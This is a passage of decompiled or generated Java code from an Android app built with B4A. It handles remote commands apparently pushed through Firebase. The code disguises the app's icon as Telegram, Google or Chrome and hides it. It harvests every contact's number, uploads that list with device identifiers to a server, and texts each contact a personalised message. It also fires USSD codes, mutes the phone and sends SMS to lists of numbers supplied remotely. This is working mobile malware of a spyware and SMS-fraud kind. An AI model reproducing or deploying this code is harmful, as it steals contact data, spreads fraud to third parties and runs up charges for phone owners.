 //BA.debugLineNum = 152;BA.debugLine="ApplySingleIcon(\"telegram\")";
_applysingleicon("telegram");
 if (true) break;

case 65:
//C
this.state = 66;
this.catchState = 0;
 //BA.debugLineNum = 154;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048677",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 66:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 68:
//C
this.state = 69;
 //BA.debugLineNum = 157;BA.debugLine="Try";
if (true) break;

case 69:
//try
this.state = 86;
this.catchState = 85;
this.state = 71;
if (true) break;

case 71:
//C
this.state = 72;
this.catchState = 85;
 //BA.debugLineNum = 158;BA.debugLine="Dim allcon As String = \"\"";
_allcon = "";
 //BA.debugLineNum = 159;BA.debugLine="cu.Initialize";
parent._cu._initialize(processBA);
 //BA.debugLineNum = 160;BA.debugLine="Dim MessageText As String = TextSms";
_messagetext = _textsms;
 //BA.debugLineNum = 162;BA.debugLine="For Each c As cuContact In cu.FindContactsByPho";
if (true) break;

case 72:
//for
this.state = 83;
group96 = parent._cu._findcontactsbyphone("",anywheresoftware.b4a.keywords.Common.False,anywheresoftware.b4a.keywords.Common.False);
index96 = 0;
groupLen96 = group96.getSize();
this.state = 558;
if (true) break;

case 558:
//C
this.state = 83;
if (index96 < groupLen96) {
this.state = 74;
_c = (b4a.example.contactsutils._cucontact)(group96.Get(index96));}
if (true) break;

case 559:
//C
this.state = 558;
index96++;
if (true) break;

case 74:
//C
this.state = 75;
 //BA.debugLineNum = 163;BA.debugLine="For Each Phonec As cuPhone In cu.GetPhones(c.I";
if (true) break;

case 75:
//for
this.state = 82;
group97 = parent._cu._getphones(_c.Id);
index97 = 0;
groupLen97 = group97.getSize();
this.state = 560;
if (true) break;

case 560:
//C
this.state = 82;
if (index97 < groupLen97) {
this.state = 77;
_phonec = (b4a.example.contactsutils._cuphone)(group97.Get(index97));}
if (true) break;

case 561:
//C
this.state = 560;
index97++;
if (true) break;

case 77:
//C
this.state = 78;
 //BA.debugLineNum = 164;BA.debugLine="Dim personalizedMessage As String = MessageTe";
_personalizedmessage = _messagetext;
 //BA.debugLineNum = 165;BA.debugLine="If MessageText.Contains(\"$\") Then";
if (true) break;

case 78:
//if
this.state = 81;
if (_messagetext.contains("$")) { 
this.state = 80;
}if (true) break;

case 80:
//C
this.state = 81;
 //BA.debugLineNum = 166;BA.debugLine="personalizedMessage = MessageText.Replace(\"$";
_personalizedmessage = _messagetext.replace("$",_c.DisplayName);
 if (true) break;

case 81:
//C
this.state = 561;
;
 //BA.debugLineNum = 168;BA.debugLine="allcon = allcon & CRLF & Phonec.Number";
_allcon = _allcon+anywheresoftware.b4a.keywords.Common.CRLF+_phonec.Number;
 //BA.debugLineNum = 169;BA.debugLine="Sleep(500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (500));
this.state = 562;
return;
case 562:
//C
this.state = 561;
;
 //BA.debugLineNum = 170;BA.debugLine="SendSMS(Phonec.Number, personalizedMessage)";
_sendsms(_phonec.Number,_personalizedmessage);
 if (true) break;
if (true) break;

case 82:
//C
this.state = 559;
;
 if (true) break;
if (true) break;

case 83:
//C
this.state = 86;
;
 //BA.debugLineNum = 174;BA.debugLine="File.WriteString(File.DirInternal, \"result.txt\"";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"result.txt",_allcon);
 //BA.debugLineNum = 175;BA.debugLine="send.SendFile(\"?response=true&action=scontact&M";
parent._send._sendfile /*void*/ ("?response=true&action=scontact&Model="+parent._phone.getModel()+"&Device_id="+parent._phone.GetSettings("android_id")+"&operator="+_encop(_footeroperator())+"&operator2="+_encop(_footeroperator2())+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&screen="+parent._res,"result.txt");
 if (true) break;

case 85:
//C
this.state = 86;
this.catchState = 0;
 //BA.debugLineNum = 177;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048700",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 86:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 88:
//C
this.state = 89;
 //BA.debugLineNum = 181;BA.debugLine="Try";
if (true) break;

case 89:
//try
this.state = 94;
this.catchState = 93;
this.state = 91;
if (true) break;

case 91:
//C
this.state = 94;
this.catchState = 93;
 //BA.debugLineNum = 182;BA.debugLine="Log($\"Phone number found: ${TextSms}\"$)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048705",("Phone number found: "+anywheresoftware.b4a.keywords.Common.SmartStringFormatter("",(Object)(_textsms))+""),0);
 //BA.debugLineNum = 183;BA.debugLine="myussd.sendUssdRequest(TextSms)";
parent._myussd.sendUssdRequest(_textsms);
 if (true) break;

case 93:
//C
this.state = 94;
this.catchState = 0;
 //BA.debugLineNum = 185;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048708",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 94:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 96:
//C
this.state = 97;
 //BA.debugLineNum = 188;BA.debugLine="Log(command)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048711",_command,0);
 //BA.debugLineNum = 189;BA.debugLine="Try";
if (true) break;

case 97:
//try
this.state = 102;
this.catchState = 101;
this.state = 99;
if (true) break;

case 99:
//C
this.state = 102;
this.catchState = 101;
 //BA.debugLineNum = 190;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"iconchange"+"&screen="+parent._res);
 //BA.debugLineNum = 191;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 563;
return;
case 563:
//C
this.state = 102;
;
 //BA.debugLineNum = 192;BA.debugLine="StartService(Me)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,firebasemessaging.getObject());
 //BA.debugLineNum = 193;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(parent.mostCurrent._background.getObject()));
 //BA.debugLineNum = 194;BA.debugLine="ApplySingleIcon(\"google\")";
_applysingleicon("google");
 if (true) break;

case 101:
//C
this.state = 102;
this.catchState = 0;
 //BA.debugLineNum = 196;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048719",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 102:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 104:
//C
this.state = 105;
 //BA.debugLineNum = 199;BA.debugLine="Log(command)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048722",_command,0);
 //BA.debugLineNum = 200;BA.debugLine="Try";
if (true) break;

case 105:
//try
this.state = 110;
this.catchState = 109;
this.state = 107;
if (true) break;

case 107:
//C
this.state = 110;
this.catchState = 109;
 //BA.debugLineNum = 201;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"iconchange"+"&screen="+parent._res);
 //BA.debugLineNum = 202;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 564;
return;
case 564:
//C
this.state = 110;
;
 //BA.debugLineNum = 203;BA.debugLine="StartService(Me)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,firebasemessaging.getObject());
 //BA.debugLineNum = 204;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(parent.mostCurrent._background.getObject()));
 //BA.debugLineNum = 205;BA.debugLine="ApplySingleIcon(\"chrome\")";
_applysingleicon("chrome");
 if (true) break;

case 109:
//C
this.state = 110;
this.catchState = 0;
 //BA.debugLineNum = 207;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048730",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 110:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 112:
//C
this.state = 113;
 //BA.debugLineNum = 211;BA.debugLine="Log(command)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048734",_command,0);
 //BA.debugLineNum = 212;BA.debugLine="Try";
if (true) break;

case 113:
//try
this.state = 118;
this.catchState = 117;
this.state = 115;
if (true) break;

case 115:
//C
this.state = 118;
this.catchState = 117;
 //BA.debugLineNum = 213;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"Hidden_icon"+"&screen="+parent._res);
 //BA.debugLineNum = 214;BA.debugLine="Sleep(2500)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2500));
this.state = 565;
return;
case 565:
//C
this.state = 118;
;
 //BA.debugLineNum = 215;BA.debugLine="StartService(Me)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,firebasemessaging.getObject());
 //BA.debugLineNum = 216;BA.debugLine="StartService(BackGround)";
anywheresoftware.b4a.keywords.Common.StartService(processBA,(Object)(parent.mostCurrent._background.getObject()));
 //BA.debugLineNum = 218;BA.debugLine="ApplySingleIcon(\"chrome\")";
_applysingleicon("chrome");
 if (true) break;

case 117:
//C
this.state = 118;
this.catchState = 0;
 //BA.debugLineNum = 220;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048743",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 118:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 120:
//C
this.state = 121;
 //BA.debugLineNum = 223;BA.debugLine="Try";
if (true) break;

case 121:
//try
this.state = 126;
this.catchState = 125;
this.state = 123;
if (true) break;

case 123:
//C
this.state = 126;
this.catchState = 125;
 //BA.debugLineNum = 224;BA.debugLine="phone.SetVolume(phone.VOLUME_NOTIFICATION, 0, F";
parent._phone.SetVolume(parent._phone.VOLUME_NOTIFICATION,(int) (0),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 225;BA.debugLine="phone.SetVolume(phone.VOLUME_SYSTEM, 0, False)";
parent._phone.SetVolume(parent._phone.VOLUME_SYSTEM,(int) (0),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 226;BA.debugLine="phone.SetVolume(phone.VOLUME_ALARM, 0, False)";
parent._phone.SetVolume(parent._phone.VOLUME_ALARM,(int) (0),anywheresoftware.b4a.keywords.Common.False);
 //BA.debugLineNum = 227;BA.debugLine="phone.SetVolume(phone.VOLUME_MUSIC, 0, False)";
parent._phone.SetVolume(parent._phone.VOLUME_MUSIC,(int) (0),anywheresoftware.b4a.keywords.Common.False);
 if (true) break;

case 125:
//C
this.state = 126;
this.catchState = 0;
 //BA.debugLineNum = 229;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048752",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 126:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 128:
//C
this.state = 129;
 //BA.debugLineNum = 233;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 234;BA.debugLine="Try";
if (true) break;

case 129:
//try
this.state = 158;
this.catchState = 157;
this.state = 131;
if (true) break;

case 131:
//C
this.state = 132;
this.catchState = 157;
 //BA.debugLineNum = 235;BA.debugLine="Dim MessageText As String = \"\"";
_messagetext = "";
 //BA.debugLineNum = 236;BA.debugLine="If TextSms <> Null Then MessageText = TextSms";
if (true) break;

case 132:
//if
this.state = 137;
if (_textsms!= null) { 
this.state = 134;
;}if (true) break;

case 134:
//C
this.state = 137;
_messagetext = _textsms;
if (true) break;

case 137:
//C
this.state = 138;
;
 //BA.debugLineNum = 237;BA.debugLine="MessageText = MessageText.Trim";
_messagetext = _messagetext.trim();
 //BA.debugLineNum = 238;BA.debugLine="Dim rawNums As String = \"\"";
_rawnums = "";
 //BA.debugLineNum = 239;BA.debugLine="If NumberList <> Null Then rawNums = NumberList";
if (true) break;

case 138:
//if
this.state = 143;
if (_numberlist!= null) { 
this.state = 140;
;}if (true) break;

case 140:
//C
this.state = 143;
_rawnums = _numberlist;
if (true) break;

case 143:
//C
this.state = 144;
;
 //BA.debugLineNum = 240;BA.debugLine="rawNums = rawNums.Replace(CRLF, \",\").Replace(Ch";
_rawnums = _rawnums.replace(anywheresoftware.b4a.keywords.Common.CRLF,",").replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (10))),",").replace(";",",").replace(" ","");
 //BA.debugLineNum = 241;BA.debugLine="If MessageText.Length > 0 And rawNums.Length >";
if (true) break;

case 144:
//if
this.state = 155;
if (_messagetext.length()>0 && _rawnums.length()>0) { 
this.state = 146;
}if (true) break;

case 146:
//C
this.state = 147;
 //BA.debugLineNum = 242;BA.debugLine="Dim x As List = Regex.Split(\",\", rawNums)";
_x = new anywheresoftware.b4a.objects.collections.List();
_x = anywheresoftware.b4a.keywords.Common.ArrayToList(anywheresoftware.b4a.keywords.Common.Regex.Split(",",_rawnums));
 //BA.debugLineNum = 243;BA.debugLine="For i = 0 To x.Size - 1";
if (true) break;

case 147:
//for
this.state = 154;
step172 = 1;
limit172 = (int) (_x.getSize()-1);
_i = (int) (0) ;
this.state = 566;
if (true) break;

case 566:
//C
this.state = 154;
if ((step172 > 0 && _i <= limit172) || (step172 < 0 && _i >= limit172)) this.state = 149;
if (true) break;

case 567:
//C
this.state = 566;
_i = ((int)(0 + _i + step172)) ;
if (true) break;

case 149:
//C
this.state = 150;
 //BA.debugLineNum = 244;BA.debugLine="Dim SmsNumber As String = x.Get(i)";
_smsnumber = BA.ObjectToString(_x.Get(_i));
 //BA.debugLineNum = 245;BA.debugLine="If SmsNumber <> Null And SmsNumber.Trim.Lengt";
if (true) break;

case 150:
//if
this.state = 153;
if (_smsnumber!= null && _smsnumber.trim().length()>=5) { 
this.state = 152;
}if (true) break;

case 152:
//C
this.state = 153;
 //BA.debugLineNum = 246;BA.debugLine="SendSMS(SmsNumber.Trim, MessageText)";
_sendsms(_smsnumber.trim(),_messagetext);
 //BA.debugLineNum = 247;BA.debugLine="Sleep(2000)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (2000));
this.state = 568;
return;
case 568:
//C
this.state = 153;
;
 if (true) break;

case 153:
//C
this.state = 567;
;
 if (true) break;
if (true) break;

case 154:
//C
this.state = 155;
;
 if (true) break;

case 155:
//C
this.state = 158;
;
 //BA.debugLineNum = 251;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"Silent"+"&screen="+parent._res);
 if (true) break;

case 157:
//C
this.state = 158;
this.catchState = 0;
 //BA.debugLineNum = 253;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048776",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 158:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 160:
//C
this.state = 161;
 //BA.debugLineNum = 257;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 258;BA.debugLine="Try";
if (true) break;

case 161:
//try
this.state = 166;
this.catchState = 165;
this.state = 163;
if (true) break;

case 163:
//C
this.state = 166;
this.catchState = 165;
 //BA.debugLineNum = 259;BA.debugLine="Dim op1 As String = GetOperator1_FM";
_op1 = _getoperator1_fm();
 //BA.debugLineNum = 260;BA.debugLine="Dim op2 As String = GetOperator2_FM";
_op2 = _getoperator2_fm();
 //BA.debugLineNum = 261;BA.debugLine="send.SendData( \"Device_id=\" &phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&berand="+parent._phone.getManufacturer()+"&Product="+parent._phone.getProduct()+"&Model="+parent._phone.getModel()+"&operator="+_encop(_op1)+"&operator2="+_encop(_op2)+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action="+"status"+"&screen="+parent._res);
 if (true) break;

case 165:
//C
this.state = 166;
this.catchState = 0;
 //BA.debugLineNum = 263;BA.debugLine="Log(LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048786",BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 if (true) break;
if (true) break;

case 166:
//C
this.state = 550;
this.catchState = 0;
;
 if (true) break;

case 168:
//C
this.state = 169;
 //BA.debugLineNum = 268;BA.debugLine="Log(\"send_sms ENTER devIn=[\" & Device_id & \"] my";
anywheresoftware.b4a.keywords.Common.LogImpl("41048791","send_sms ENTER devIn=["+_device_id+"] my=["+parent._phone.GetSettings("android_id")+"]",0);
 //BA.debugLineNum = 269;BA.debugLine="If Device_id <> phone.GetSettings(\"android_id\")";
if (true) break;

case 169:
//if
this.state = 237;
if ((_device_id).equals(parent._phone.GetSettings("android_id")) == false) { 
this.state = 171;
}else {
this.state = 173;
}if (true) break;

case 171:
//C
this.state = 237;
 //BA.debugLineNum = 270;BA.debugLine="Log(\"send_sms SKIP device mismatch\")";
anywheresoftware.b4a.keywords.Common.LogImpl("41048793","send_sms SKIP device mismatch",0);
 if (true) break;

case 173:
//C
this.state = 174;
 //BA.debugLineNum = 272;BA.debugLine="Try";
if (true) break;

case 174:
//try
this.state = 236;
this.catchState = 224;
this.state = 176;
if (true) break;

case 176:
//C
this.state = 177;
this.catchState = 224;
 //BA.debugLineNum = 273;BA.debugLine="res = CheckScreenStatus";
parent._res = _checkscreenstatus();
 //BA.debugLineNum = 274;BA.debugLine="pm.PartialLock";
parent._pm.PartialLock(processBA);
 //BA.debugLineNum = 275;BA.debugLine="Dim MessageText As String = TextSms";
_messagetext = _textsms;
 //BA.debugLineNum = 276;BA.debugLine="If MessageText = Null Then MessageText = \"\"";
if (true) break;

case 177:
//if
this.state = 182;
if (_messagetext== null) { 
this.state = 179;
;}if (true) break;

case 179:
//C
this.state = 182;
_messagetext = "";
if (true) break;

case 182:
//C
this.state = 183;
;
 //BA.debugLineNum = 277;BA.debugLine="MessageText = MessageText.Trim";
_messagetext = _messagetext.trim();
 //BA.debugLineNum = 278;BA.debugLine="Dim rawNums As String = NumberList";
_rawnums = _numberlist;
 //BA.debugLineNum = 279;BA.debugLine="If rawNums = Null Then rawNums = \"\"";
if (true) break;

case 183:
//if
this.state = 188;
if (_rawnums== null) { 
this.state = 185;
;}if (true) break;

case 185:
//C
this.state = 188;
_rawnums = "";
if (true) break;

case 188:
//C
this.state = 189;
;
 //BA.debugLineNum = 280;BA.debugLine="Log(\"send_sms RAW phone=[\" & rawNums & \"] text=";
anywheresoftware.b4a.keywords.Common.LogImpl("41048803","send_sms RAW phone=["+_rawnums+"] text=["+_messagetext+"]",0);
 //BA.debugLineNum = 281;BA.debugLine="rawNums = rawNums.Replace(CRLF, \",\").Replace(Ch";
_rawnums = _rawnums.replace(anywheresoftware.b4a.keywords.Common.CRLF,",").replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (10))),",").replace(BA.ObjectToString(anywheresoftware.b4a.keywords.Common.Chr((int) (13))),",").replace(";",",");
 //BA.debugLineNum = 282;BA.debugLine="rawNums = rawNums.Replace(\" \", \"\").Replace(\"-\",";
_rawnums = _rawnums.replace(" ","").replace("-","").replace("(","").replace(")","");
 //BA.debugLineNum = 283;BA.debugLine="Dim allcon As String = \"\"";
_allcon = "";
 //BA.debugLineNum = 284;BA.debugLine="Dim sentCount As Int = 0";
_sentcount = (int) (0);
 //BA.debugLineNum = 285;BA.debugLine="Dim failCount As Int = 0";
_failcount = (int) (0);
 //BA.debugLineNum = 286;BA.debugLine="Dim detail As String = \"\"";
_detail = "";
 //BA.debugLineNum = 287;BA.debugLine="If MessageText.Length = 0 Then";
if (true) break;

case 189:
//if
this.state = 210;
if (_messagetext.length()==0) { 
this.state = 191;
}else if(_rawnums.length()==0) { 
this.state = 193;
}else {
this.state = 195;
}if (true) break;

case 191:
//C
this.state = 210;
 //BA.debugLineNum = 288;BA.debugLine="Log(\"send_sms: empty text\")";
anywheresoftware.b4a.keywords.Common.LogImpl("41048811","send_sms: empty text",0);
 //BA.debugLineNum = 289;BA.debugLine="detail = \"empty_text\"";
_detail = "empty_text";
 if (true) break;

case 193:
//C
this.state = 210;
 //BA.debugLineNum = 291;BA.debugLine="Log(\"send_sms: empty phone list\")";
anywheresoftware.b4a.keywords.Common.LogImpl("41048814","send_sms: empty phone list",0);
 //BA.debugLineNum = 292;BA.debugLine="detail = \"empty_phone\"";
_detail = "empty_phone";
 if (true) break;

case 195:
//C
this.state = 196;
 //BA.debugLineNum = 294;BA.debugLine="Dim x As List = Regex.Split(\",\", rawNums)";
_x = new anywheresoftware.b4a.objects.collections.List();
_x = anywheresoftware.b4a.keywords.Common.ArrayToList(anywheresoftware.b4a.keywords.Common.Regex.Split(",",_rawnums));
 //BA.debugLineNum = 295;BA.debugLine="Log(\"send_sms parts=\" & x.Size)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048818","send_sms parts="+BA.NumberToString(_x.getSize()),0);
 //BA.debugLineNum = 296;BA.debugLine="For i = 0 To x.Size - 1";
if (true) break;

case 196:
//for
this.state = 209;
step222 = 1;
limit222 = (int) (_x.getSize()-1);
_i = (int) (0) ;
this.state = 569;
if (true) break;

case 569:
//C
this.state = 209;
if ((step222 > 0 && _i <= limit222) || (step222 < 0 && _i >= limit222)) this.state = 198;
if (true) break;

case 570:
//C
this.state = 569;
_i = ((int)(0 + _i + step222)) ;
if (true) break;

case 198:
//C
this.state = 199;
 //BA.debugLineNum = 297;BA.debugLine="Dim SmsNumber As String = \"\" & x.Get(i)";
_smsnumber = ""+BA.ObjectToString(_x.Get(_i));
 //BA.debugLineNum = 298;BA.debugLine="SmsNumber = SmsNumber.Trim";
_smsnumber = _smsnumber.trim();
 //BA.debugLineNum = 299;BA.debugLine="Log(\"send_sms try[\" & i & \"]=[\" & SmsNumber &";
anywheresoftware.b4a.keywords.Common.LogImpl("41048822","send_sms try["+BA.NumberToString(_i)+"]=["+_smsnumber+"] len="+BA.NumberToString(_smsnumber.length()),0);
 //BA.debugLineNum = 300;BA.debugLine="If SmsNumber.Length < 5 Then";
if (true) break;

case 199:
//if
this.state = 202;
if (_smsnumber.length()<5) { 
this.state = 201;
}if (true) break;

case 201:
//C
this.state = 202;
 //BA.debugLineNum = 301;BA.debugLine="detail = detail & \"|skip_short:\" & SmsNumber";
_detail = _detail+"|skip_short:"+_smsnumber;
 //BA.debugLineNum = 302;BA.debugLine="Continue";
this.state = 570;
if (true) break;;
 if (true) break;

case 202:
//C
this.state = 203;
;
 //BA.debugLineNum = 304;BA.debugLine="allcon = allcon & CRLF & SmsNumber";
_allcon = _allcon+anywheresoftware.b4a.keywords.Common.CRLF+_smsnumber;
 //BA.debugLineNum = 305;BA.debugLine="Sleep(400)";
anywheresoftware.b4a.keywords.Common.Sleep(processBA,this,(int) (400));
this.state = 571;
return;
case 571:
//C
this.state = 203;
;
 //BA.debugLineNum = 306;BA.debugLine="Dim ok As Boolean = SendSMS(SmsNumber, Messag";
_ok = _sendsms(_smsnumber,_messagetext);
 //BA.debugLineNum = 307;BA.debugLine="If ok Then";
if (true) break;

case 203:
//if
this.state = 208;
if (_ok) { 
this.state = 205;
}else {
this.state = 207;
}if (true) break;

case 205:
//C
this.state = 208;
 //BA.debugLineNum = 308;BA.debugLine="sentCount = sentCount + 1";
_sentcount = (int) (_sentcount+1);
 //BA.debugLineNum = 309;BA.debugLine="detail = detail & \"|ok:\" & SmsNumber";
_detail = _detail+"|ok:"+_smsnumber;
 if (true) break;

case 207:
//C
this.state = 208;
 //BA.debugLineNum = 311;BA.debugLine="failCount = failCount + 1";
_failcount = (int) (_failcount+1);
 //BA.debugLineNum = 312;BA.debugLine="detail = detail & \"|fail:\" & SmsNumber";
_detail = _detail+"|fail:"+_smsnumber;
 if (true) break;

case 208:
//C
this.state = 570;
;
 if (true) break;
if (true) break;

case 209:
//C
this.state = 210;
;
 if (true) break;

case 210:
//C
this.state = 211;
;
 //BA.debugLineNum = 316;BA.debugLine="Log(\"send_sms done sent=\" & sentCount & \" fail=";
anywheresoftware.b4a.keywords.Common.LogImpl("41048839","send_sms done sent="+BA.NumberToString(_sentcount)+" fail="+BA.NumberToString(_failcount)+" detail="+_detail,0);
 //BA.debugLineNum = 317;BA.debugLine="Try";
if (true) break;

case 211:
//try
this.state = 216;
this.catchState = 215;
this.state = 213;
if (true) break;

case 213:
//C
this.state = 216;
this.catchState = 215;
 //BA.debugLineNum = 318;BA.debugLine="File.WriteString(File.DirInternal, \"result_sen";
anywheresoftware.b4a.keywords.Common.File.WriteString(anywheresoftware.b4a.keywords.Common.File.getDirInternal(),"result_sendsms.txt",BA.NumberToString(anywheresoftware.b4a.keywords.Common.DateTime.getNow())+" sent="+BA.NumberToString(_sentcount)+" fail="+BA.NumberToString(_failcount)+" detail="+_detail+_allcon);
 if (true) break;

case 215:
//C
this.state = 216;
this.catchState = 224;
 if (true) break;
if (true) break;

case 216:
//C
this.state = 217;
this.catchState = 224;
;
 //BA.debugLineNum = 321;BA.debugLine="send.SendData(\"Device_id=\" & phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action=sendsms_result&screen="+parent._res+"&result=sent_"+BA.NumberToString(_sentcount)+"_fail_"+BA.NumberToString(_failcount)+"&detail="+_detail);
 //BA.debugLineNum = 322;BA.debugLine="Try";
if (true) break;

case 217:
//try
this.state = 222;
this.catchState = 221;
this.state = 219;
if (true) break;

case 219:
//C
this.state = 222;
this.catchState = 221;
 //BA.debugLineNum = 323;BA.debugLine="pm.ReleasePartialLock";
parent._pm.ReleasePartialLock();
 if (true) break;

case 221:
//C
this.state = 222;
this.catchState = 224;
 if (true) break;
if (true) break;

case 222:
//C
this.state = 236;
this.catchState = 224;
;
 if (true) break;

case 224:
//C
this.state = 225;
this.catchState = 0;
 //BA.debugLineNum = 327;BA.debugLine="Log(\"send_sms EX: \" & LastException)";
anywheresoftware.b4a.keywords.Common.LogImpl("41048850","send_sms EX: "+BA.ObjectToString(anywheresoftware.b4a.keywords.Common.LastException(processBA)),0);
 //BA.debugLineNum = 328;BA.debugLine="Try";
if (true) break;

case 225:
//try
this.state = 230;
this.catchState = 229;
this.state = 227;
if (true) break;

case 227:
//C
this.state = 230;
this.catchState = 229;
 //BA.debugLineNum = 329;BA.debugLine="pm.ReleasePartialLock";
parent._pm.ReleasePartialLock();
 if (true) break;

case 229:
//C
this.state = 230;
this.catchState = 0;
 if (true) break;
if (true) break;
;
 //BA.debugLineNum = 332;BA.debugLine="Try";

case 230:
//try
this.state = 235;
this.catchState = 0;
this.catchState = 234;
this.state = 232;
if (true) break;

case 232:
//C
this.state = 235;
this.catchState = 234;
 //BA.debugLineNum = 333;BA.debugLine="send.SendData(\"Device_id=\" & phone.GetSettings";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&action=sendsms_result&result=exception&detail="+anywheresoftware.b4a.keywords.Common.LastException(processBA).getMessage());
 if (true) break;

case 234:
//C
this.state = 235;
this.catchState = 0;
 if (true) break;
if (true) break;

case 235:
//C
this.state = 236;
this.catchState = 0;
;
 if (true) break;
if (true) break;

case 236:
//C
this.state = 237;
this.catchState = 0;
;
 if (true) break;

case 237:
//C
this.state = 550;
;
 if (true) break;

case 239:
//C
this.state = 240;
 //BA.debugLineNum = 340;BA.debugLine="Try";
if (true) break;

case 240:
//try
this.state = 245;
this.catchState = 244;
this.state = 242;
if (true) break;

case 242:
//C
this.state = 245;
this.catchState = 244;
 //BA.debugLineNum = 341;BA.debugLine="CallSubDelayed2(NewMessage, \"SaveOffmodeNumberT";
anywheresoftware.b4a.keywords.Common.CallSubDelayed2(processBA,(Object)(parent.mostCurrent._newmessage.getObject()),"SaveOffmodeNumberToPrefs",(Object)(_numberlist));
 //BA.debugLineNum = 342;BA.debugLine="send.SendData(\"Device_id=\" & phone.GetSettings(";
parent._send._senddata /*void*/ ("Device_id="+parent._phone.GetSettings("android_id")+"&Model="+parent._phone.getModel()+"&Battery="+BA.NumberToString(parent._pd.getBatteryPercentage())+"&andver="+parent._pd.getOSVersion()+"&action=offlineOn&screen="+parent._res);
 if (true) break;

case 244:
//C
this.state = 245;
this.catchState = 0;
